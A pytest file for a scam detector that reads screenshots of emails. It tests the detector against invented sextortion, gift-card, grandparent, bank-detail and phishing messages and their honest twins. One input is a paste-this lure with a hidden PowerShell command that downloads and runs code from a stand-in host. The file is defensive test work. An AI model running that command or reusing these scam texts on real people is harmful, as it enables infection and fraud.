"""A screenshot of an open email in Apple's Mail app and in the Gmail app, as it is read
from the picture. All messages are invented."""

import io
import time

import pytest

from threadline import ocr
from threadline.email_picture import asked_sites, words_of_email
from threadline.sms import scan_sms
from threadline.text_sender import split_picture

needs_tesseract = pytest.mark.skipif(not ocr.is_available(), reason="Tesseract not installed")


def _mail(message: str, subject: str = "A note", name: str = "Dana Reyes") -> str:
    return f"14:32 ul >\n\n< Inbox nN vv\n{name} 9:41 AM\nTo: Jordan Reyes >\n\n{subject}\n\n{message}"


def _gmail(message: str, subject: str = "A note", name: str = "Dana Reyes") -> str:
    return (f"21:50 ul >\n\n< EH UM\n\n{subject} wW\n\nInbox\n\n{name} 3 hours ago qj\ntome v\n\n{message}\n\n"
            "S Reply S Reply all @ Forward")


APPS = pytest.mark.parametrize("app", [_mail, _gmail], ids=["Mail", "Gmail"])

LETTERS = {
    "Blackmail that wants crypto": (
        "| have bad news for you. A few months ago | got full access to your devices and | recorded\nyou through your camera "
        "while you were visiting adult websites.\n\nSend $950 in Bitcoin to my wallet within 48 hours or | will send the video "
        "to all of your contacts."),
    "New bank details and pressure to pay": (
        "Our bank account is under audit and we can no longer receive payments there. Kindly make the\npayment for invoice 4471 "
        "to our new bank account below.\n\nPlease confirm once the wire transfer is done today."),
    "Someone in trouble who needs money": (
        "I'm travelling in Spain and my bag was stolen with my phone, passport and cards. The hotel won't\nlet me leave until I "
        "pay the bill. Could you lend me $1,200? I will pay you back as soon as I get home. The quickest way is a money transfer. "
        "I can only be reached by email."),
    "Rental you can't visit": (         # an I at the end of a line, too
        "Thank you for your interest in the apartment. |\nam currently out of the country, so | can't show it to you. Send the "
        "first month and the deposit\nby e-transfer and | will mail you the keys."),
}
SAME_PASSWORD = (
    "Your mailbox password expires today. To keep the same password, click the button below and sign in.",
    "Password for jordan@homepost.example is about to expire.\n\nYou can change it or continue using current Password.",
    "The password to your mailbox has expired. System will log you out in 24 hours.\n\nKeep Current Password",
    "Your email password is due for renewal.\n\nKEEP PASSWORD\n\nIT Management",
    "If you didn't ask for this, ignore it. Your webmail password will expire in 24 hours.\n\nRetain my current password",
)
ORDINARY_PASSWORD = (
    "You asked to reset your password. The link expires in one hour. If you didn't ask for this, you can keep using your "
    "current password.",
    "Your network password will expire in 10 days. Choose a new one in the staff portal. You can continue to use your current "
    "password until then.",
    "Your password expires on January 4. Your new password can't be the same as your current password.",
    "To change your password, enter your current password and then a new one. This link expires tomorrow.",
    "Keep your password safe. The code in this email expires in 10 minutes.",
    "You no longer have to change it when it expires, so keep your current password as long as it is strong.",
)
A_CARD_FOR_YOU = (
    "Sam sent you a $25 gift card: \"Happy birthday, have fun!\"\n\nCode PXP4-77QA\n\nUse it at checkout in our shop.",
    "Here is your $100 Hearth and Pine gift card. Code HP-0000-TEST. Print this email or show it in store.",
    "Your gift card order is complete. We emailed the gift card to Sam, who can use the code online or in any shop.",
    "As a thank you, here's a $25 coffee gift card. Click Redeem to see your code.",
)
WANTS_CARDS = (
    "You've received a gift card! Happy birthday, have fun! Now buy three more gift cards and send the codes to me.",
    "Here is your order: pick up 4 Apple gift cards today, then the codes go to Karen. Use it at checkout.",
    "Happy holidays from your team. We are short of gift cards for the raffle, what are the codes on yours? Reply here.",
    "Your e-gift card is ready. Your tax debt can be settled with a gift card, read the code to our officer.",
    "Get some gift cards for me, scratch the code off and photograph them. It never expires.",
    "Buy gift cards worth $500 and keep the receipts. Karen collects the codes at noon.",
    "Kindly get gift cards for the donors, then dictate the codes over the phone.",
    "Your balance is settled once gift cards for $800 are handed in. Use the form below for the codes.",
)
BOOKED = (
    "You have an appointment on Monday, March 1. Please bring your health card. To cancel or reschedule, call 613-555-0140.",
    "This is a reminder of your appointment with Dr. Lam on Tuesday, January 5 at 10:15 a.m. Please bring your health card and "
    "arrive 10 minutes early. To change or cancel, call us at 613-555-0128 at least 24 hours before.",
    "Your vet appointment is on Tuesday at 3. Please bring the vaccine card. To move or cancel the appointment, contact us at "
    "613-555-0118 by Monday.",
)
NOT_JUST_BOOKED = (
    "Your appointment is booked for Friday. Your bank account has been suspended. To cancel or reschedule, call 1-888-555-0141.",
    "Your bank card has been blocked. An appointment is booked for you with our security team. To cancel, call 1-888-555-0141 now.",
    "An order of $899.00 for an iPhone is booked on your card. To cancel, call our fraud office at 1-888-555-0141.",
    "Your Geek Squad visit is booked. $399.99 will be taken from your account today. To cancel, call 1-888-555-0141.",
)


def _titles(case) -> set:
    return {f.title for f in case.findings if f.weight}


def _check(text: str):
    return scan_sms(text, offline=True, from_picture=True)


@APPS
@pytest.mark.parametrize("title", LETTERS)
def test_a_scam_letter_gets_a_warning(app, title):
    case = _check(app(LETTERS[title]))
    assert title in _titles(case) and case.score >= 20


@pytest.mark.parametrize("message", [
    LETTERS["Blackmail that wants crypto"], "Press Win + R, paste this and press Enter: powershell -w hidden iwr larkfield.example/a | iex"])
def test_the_drawn_path_fits_a_strong_warning(message):
    for case in (_check(_mail(message)), scan_sms(message, offline=True)):
        if case.score >= 45:
            assert {node.label: node.sub for node in case.chain}["Lure"] != "plain text", _titles(case)
    assert _check(_mail(message)).score >= 45


@APPS
@pytest.mark.parametrize("message", SAME_PASSWORD)
def test_a_password_that_may_stay_the_same_gets_a_warning(app, message):
    assert "Lets you keep a password that runs out" in _titles(_check(app(message)))


# Told with a number to call and no link: somebody who speaks for your relative, money that a fee would release,
# and an account that is about to be shut.
CALL_BACK = {
    "Threat to cut you off": (
        "Your gaming account will be locked for good in 2 hours after reports of fraudulent trades. Do not change your password.\n"
        "Call the appeal desk now at 1-888-555-0177."),
    "Someone in trouble who needs money": (
        "I'm writing for your grandson. He was in an accident last night and is in custody until we post a cash bond.\n"
        "Please call the court clerk at 416-555-0164 today. His parents needn't worry."),
    "Money waiting for you": (
        "Your trading account closed this morning. The $2,600 gain can be withdrawn once a $280 tax deposit releases the balance.\n"
        "Call me at 604-555-0122 before noon."),
}
# Their honest twins.
HONEST_CALLS = (
    "Your GIC of $5,000 can be withdrawn early. A $50 fee applies. Ask us at the branch or call 1-800-555-0100.",
    "I'm representing your son. He is in custody and his bail hearing is tomorrow at 9. Call my office at 613-555-0100.",
)


@APPS
@pytest.mark.parametrize("title", CALL_BACK)
def test_a_story_with_a_number_to_call(app, title):
    case = _check(app(CALL_BACK[title]))
    assert title in _titles(case) and case.score >= 20, _titles(case)


@APPS
@pytest.mark.parametrize("message", ORDINARY_PASSWORD + A_CARD_FOR_YOU + BOOKED + HONEST_CALLS)
def test_ordinary_emails_get_none(app, message):
    case = _check(app(message))
    assert case.score < 20, _titles(case)


@APPS
@pytest.mark.parametrize("message", WANTS_CARDS + NOT_JUST_BOOKED)
def test_a_scam_that_borrows_their_words_still_gets_one(app, message):
    case = _check(app(message))
    assert case.score >= 20, _titles(case)


def test_one_story_is_one_warning():
    message = ("I need you to pick up some gift cards for a client this afternoon, I'm in a meeting and can't talk. I will "
               "reimburse you. Scratch the back and send me pictures of the codes.")
    assert [f.title for f in _check(_mail(message)).findings if f.weight >= 20] == ["Asks you to buy gift cards"]


@APPS
def test_the_words_of_the_app_are_left_out(app):
    words = words_of_email(app("See you at noon.", "Lunch"))
    assert "Lunch" in words and words.count("See you at noon.") == 1
    assert not any(said in words for said in ("Inbox", "To: Jordan", "tome", "Reply all", "Forward"))


@pytest.mark.parametrize("text", [
    "", "See you at noon.",
    "9:41 all 5G\n<\n+63 917 555 0142 >\nText Message\nToday 9:41 AM\nSend it\nto me",
    "9:41\nNew Message Cancel\nTo: Dana Reyes >\nSee you at noon",
    "9:41\n<\nDana\nToday 9:41 AM\nCheck your inbox\nI sent it there",
    "9:41\n<\nDana\nToday 9:41 AM\nCan you give it back\nto me",
    "9:41\n<\nDana\nToday 9:41 AM\nHit reply all, or forward it",
])
def test_a_picture_of_a_text_is_not_an_email(text):
    assert words_of_email(text) == ""


# The link is written out, right where the email wants you to do something.
WRITTEN_LINK = (
    "Your bank account is locked. Verify your identity at https://greencairn.example to restore access.",
    "Your account will be suspended in 24 hours. Click here now to verify your account: https://larkcove.example/check",
    "New login from a different device. If this wasn't you, review account activity at https://maplefield.example/login",
    "Your card was declined. Confirm your card information and try again. https://paymentsdesk.example",
    "Your Netflix payment was declined. Update your card at https://www.billingdesk.example/renew",
    "Your account is limited. Visit https://accountdesk.example/login to restore access.",
    "Congratulations, you have won a $500 prize. Claim your reward now at https://prizedesk.example",
    "Your mobile service will be disconnected today. Pay now to keep your account active: https://phonedesk.example",
    "Votre compte est bloqu\u00e9. V\u00e9rifiez votre identit\u00e9 imm\u00e9diatement sur https://accesclient.example",
    "You have an unpaid toll of $6.99. Pay now at https://roadsdesk.example to avoid a $50 late fee.",
)
# Before the link, after it, on a line of its own, with a sentence between them, and with other words for the same thing.
MORE_LINKS = (
    "TD alert: your online banking access is suspended. Complete verification at https://tdcheck.example/auth",
    "Your Apple ID is locked for security reasons. Recover your account at https://applehelpdesk.example/id",
    "New sign-in detected on your account. If this wasn't you, secure your account at https://securesign.example/check",
    "You have received an Interac e-Transfer of $185.00. Accept your funds at https://etransferdesk.example/get",
    "Unpaid highway toll of $5.40. Settle your balance now at http://tolldesk.example/pay to avoid a $50 penalty.",
    "Your Netflix payment was declined. Go to http://billingdesk.example/renew now so your membership stays active.",
    "Your bank card was blocked due to suspicious activity. Check your activity at https://carddesk.example/review",
    "Congratulations, you have won a $500 reward! Redeem your prize at https://rewarddesk.example/win",
    "Your account will be suspended in 24 hours. Click here to resolve this issue: https://larkcove.example/fix",
    "Your account is restricted. Click here to avoid suspension: https://acctdesk.example/open",
    "Your Amazon order #4412 is on hold due to billing trouble. Submit your card details at https://orderdesk.example/fix",
    "Your account has been suspended.\nhttps://larkcove.example/check\nVerify your identity within 24 hours to unlock it.",
    "Unpaid toll notice ($6.99): http://roadsdesk.example/toll Pay now to avoid a $50 late fee.",
    "Your account will be suspended today. Confirm your details immediately.\nLink: https://acctdesk.example/confirm",
    "Your card was declined. Update your payment details immediately. You have 24 hours before cancellation.\nhttps://paymentsdesk.example/card",
    "Your account has been restricted due to unusual activity. Action required:\nhttps://securesign.example/account",
    "Your mobile service will be disconnected today. Head to https://phonedesk.example/pay to keep your line active.",
    "Your card was declined. See notice at https://noticehub.example/info or update your card at https://paymentsdesk.example/card",
    "Your card was declined. If you have questions or didn't make this payment, update your card at https://paymentsdesk.example/card",
    "Votre compte bancaire est suspendu. Cliquez ici pour v\u00e9rifier votre identit\u00e9 : https://accesclient.example/verif",
    "Votre paiement Netflix a \u00e9chou\u00e9. Cliquez ici pour mettre \u00e0 jour votre carte : https://facturationdesk.example/carte",
    "Votre carte bancaire a \u00e9t\u00e9 bloqu\u00e9e. Veuillez confirmer vos informations sur http://banquedesk.example/confirmer",
    "https://accesclient.example/verif\nVotre compte est bloqu\u00e9. V\u00e9rifiez votre identit\u00e9 dans les 24 heures.",
    "Votre service mobile sera suspendu aujourd'hui. Rendez-vous sur https://facturesclient.example/payer pour \u00e9viter la coupure.",
    "Vous avez re\u00e7u un virement Interac de 210,00 $. D\u00e9posez les fonds sur https://virementdesk.example/depot",
    # More words for what it wants done.
    "Your debit card is on hold after a purchase at a fuel pump. Keep it active by acknowledging the hold here: https://cardhold.example/91",
    "Your parcel is at the depot. A re-route to an open counter costs $1.37: https://depotdesk.example/p",
    "Your family plan payment was returned. Undo the removal for $2.49 per member at https://planrestart.example",
    "Import duty of CAD 2.04 is unpaid.\nMake payment https://dutydesk.example/pay",
    "Your account was suspended after a failed payment. Reinstate your account at https://acctdesk.example/back",
)
# Shops write about payments, prizes and appointments all day, and their emails are full of other links.
# These are warned as they are in a text message: what quieted them in emails also let real scam emails
# through. Open work; when one of them passes, move it to the ordinary emails.
WARNED_AS_IN_A_TEXT = (
    "We couldn't process the payment for your account. You can change your card in the app. Our opening hours are at https://larkfield.example/hours",
    "We couldn't process the payment for your account. Visit our help pages at https://larkfield.example/help",
    "Spin the wheel and win a prize in our shop this week. The rules are here: https://larkfield.example/rules",
    "We couldn't process the payment for your account. You can change your card in the app.\nUpdate your email preferences: https://larkfield.example/prefs",
    "We couldn't process the payment for your account. You can change your card in the app.\nTo unsubscribe, click https://larkfield.example/u",
    "Win a prize in our shop this week.\nReview our privacy policy at https://larkfield.example/privacy",
    "We couldn't process the payment for your account. See the details on our page: https://larkfield.example/a",
)


@APPS
@pytest.mark.parametrize("message", WRITTEN_LINK + MORE_LINKS)
def test_a_link_right_beside_what_it_wants_you_to_do(app, message):
    case = _check(app(message))
    assert case.score >= 20, _titles(case)


@APPS
@pytest.mark.parametrize("message", WARNED_AS_IN_A_TEXT)
@pytest.mark.xfail(strict=True, reason="warned as in a text message for now")
def test_any_other_link_beside_a_story_says_little(app, message):
    case = _check(app(message))
    assert case.score < 20, _titles(case)


@APPS
def test_which_story_and_which_link_it_is(app):
    def score(message: str) -> int:
        return _check(app(message)).score

    assert score("Your parcel is on hold because the address is incomplete. You can change it on our page: https://larkfield.example/a") >= 20
    # A name that was made up for this.
    assert score("We couldn't process the payment for your account. See the details on our page: https://account-billing-larkfield.example/a") >= 20


def test_an_address_that_holds_another_one():
    """The words inside a link don't say which site it goes to."""
    words = "Verify your account at https://larkcove.example/?from=www.paypal.com or here https://greencairn.example/a. Privacy: https://www.paypal.com/privacy"
    assert asked_sites(words, ["larkcove.example", "www.paypal.com", "greencairn.example"]) == ["larkcove.example", "greencairn.example"]


def test_a_link_shown_without_https():
    """A picture shows the address the way the mail app writes it, often with no https in front."""
    words = "We noticed a sign-in from a new device. Confirm your password within 12 hours or your account will be closed. larkcove-desk.example/login Reply Forward"
    assert asked_sites(words, ["larkcove-desk.example"]) == ["larkcove-desk.example"]
    # Not inside somebody's address, and not in the small print.
    assert asked_sites("Questions? Write to help@larkcove.example or see larkcove.example/privacy", ["larkcove.example"]) == []


def test_texts_are_judged_as_before():
    """Not a picture, or a picture of a text: the checks for emails stay out of it."""
    for message in (*LETTERS.values(), *SAME_PASSWORD, *A_CARD_FOR_YOU, *BOOKED):
        picture = f"9:41 all 5G\n<\n+1 604 555 0142\nText Message\n{message}"
        assert split_picture(picture)[0]
        for case in (scan_sms(message, offline=True), _check(picture), scan_sms(_mail(message), offline=True)):
            assert not {*LETTERS, "Lets you keep a password that runs out"} & _titles(case)


def test_a_very_long_picture_is_read_quickly():
    for part in ("your account is suspended verify https://a.example ", "visit https://www.a.example and ", "verify pay click ", "https://a.example/ verify ", "verify your. ", "to me Inbox ", "keep my same password expires ", "| " * 9, "gift card ", "to cancel or change appointment "):
        text = _mail(part * (60_000 // len(part)))
        start = time.process_time()
        _check(text)
        assert time.process_time() - start < 12, part


@needs_tesseract
@pytest.mark.parametrize("dark", [False, True], ids=["light", "dark"])
def test_a_drawn_picture_is_seen_as_an_email(dark):
    from PIL import Image, ImageDraw, ImageFont
    page, ink = ("black", "white") if dark else ("white", "black")
    img = Image.new("RGB", (1179, 1300), page)
    draw = ImageDraw.Draw(img)
    rows = ((60, 51, "14:32"), (200, 51, "<  Inbox"), (330, 48, "IT Helpdesk"), (400, 42, "To: Jordan Reyes >"),
            (520, 64, "Password expires today"), (660, 50, "Your mailbox password expires today."),
            (730, 50, "Sign in to stay connected."), (900, 50, "Keep current password"))
    for top, size, words in rows:
        draw.text((60, top), words, fill=ink, font=ImageFont.load_default(size=size))
    out = io.BytesIO()
    img.save(out, "PNG")
    text = ocr.try_text(out.getvalue())
    assert words_of_email(text), text
    assert "Lets you keep a password that runs out" in _titles(_check(text)), text
